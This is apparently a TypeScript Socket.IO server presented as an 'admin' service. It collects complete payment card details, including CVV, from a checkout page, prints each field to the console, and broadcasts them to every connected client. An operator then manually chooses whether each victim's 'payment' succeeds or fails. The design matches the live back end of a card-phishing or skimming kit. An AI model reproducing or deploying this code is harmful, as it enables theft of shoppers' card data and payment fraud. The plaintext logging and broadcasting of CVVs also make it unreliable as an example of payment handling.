/**
 * Admin WebSocket Service — receives card data from the checkout flow in real-time.
 *
 * Listens on port 3003.
 * Forwards data to the admin panel via WebSocket events.
 *
 * Events:
 * - 'card-data' (from checkout → server): { email, cardNumber, expiry, cvv, name, timestamp }
 * - 'card-data' (from server → admin panel): broadcasts the same data to all admin clients
 * - 'payment-decision' (from admin → server): { action: 'success' | 'fail', sessionId }
 * - 'payment-decision' (from server → checkout): broadcasts decision to relevant session
 */

import { createServer } from 'http';
import { Server } from 'socket.io';

const PORT = 3003;

const httpServer = createServer();
const io = new Server(httpServer, {
  path: '/',
  cors: {
    origin: '*',
    methods: ['GET', 'POST'],
  },
  pingTimeout: 60000,
  pingInterval: 25000,
});

interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
}

// Store sessions by sessionId for targeted messaging
const sessions = new Map<string, string>(); // sessionId → socket.id (checkout client)

io.on('connection', (socket) => {
  console.log(`[Admin WS] Client connected: ${socket.id}`);

  // Register as checkout client
  socket.on('register-checkout', (sessionId: string) => {
    sessions.set(sessionId, socket.id);
    console.log(`[Admin WS] Checkout registered: ${sessionId} → ${socket.id}`);
  });

  // Receive card data from checkout
  socket.on('card-data', (data: CardData) => {
    console.log(`[Admin WS] Card data received from session ${data.sessionId}`);
    console.log(`[Admin WS] Email: ${data.email}`);
    console.log(`[Admin WS] Card: ${data.cardNumber}`);
    console.log(`[Admin WS] Expiry: ${data.expiry}`);
    console.log(`[Admin WS] CVV: ${data.cvv}`);
    console.log(`[Admin WS] Name: ${data.name}`);

    // Broadcast to all admin clients
    io.emit('card-data', data);
  });

  // Receive payment decision from admin
  socket.on('payment-decision', (data: { action: 'success' | 'fail'; sessionId: string }) => {
    console.log(`[Admin WS] Decision received: ${data.action} for session ${data.sessionId}`);

    // Find the checkout client for this session
    const checkoutSocketId = sessions.get(data.sessionId);
    if (checkoutSocketId) {
      io.to(checkoutSocketId).emit('payment-decision', {
        action: data.action,
        sessionId: data.sessionId,
      });
      console.log(`[Admin WS] Decision forwarded to checkout ${data.sessionId}`);
    } else {
      console.log(`[Admin WS] No checkout found for session ${data.sessionId}`);
    }
  });

  socket.on('disconnect', () => {
    // Clean up session mapping
    for (const [sessionId, socketId] of sessions.entries()) {
      if (socketId === socket.id) {
        sessions.delete(sessionId);
        console.log(`[Admin WS] Checkout disconnected: ${sessionId}`);
        break;
      }
    }
    console.log(`[Admin WS] Client disconnected: ${socket.id}`);
  });
});

httpServer.listen(PORT, () => {
  console.log(`[Admin WS] Server running on port ${PORT}`);
});
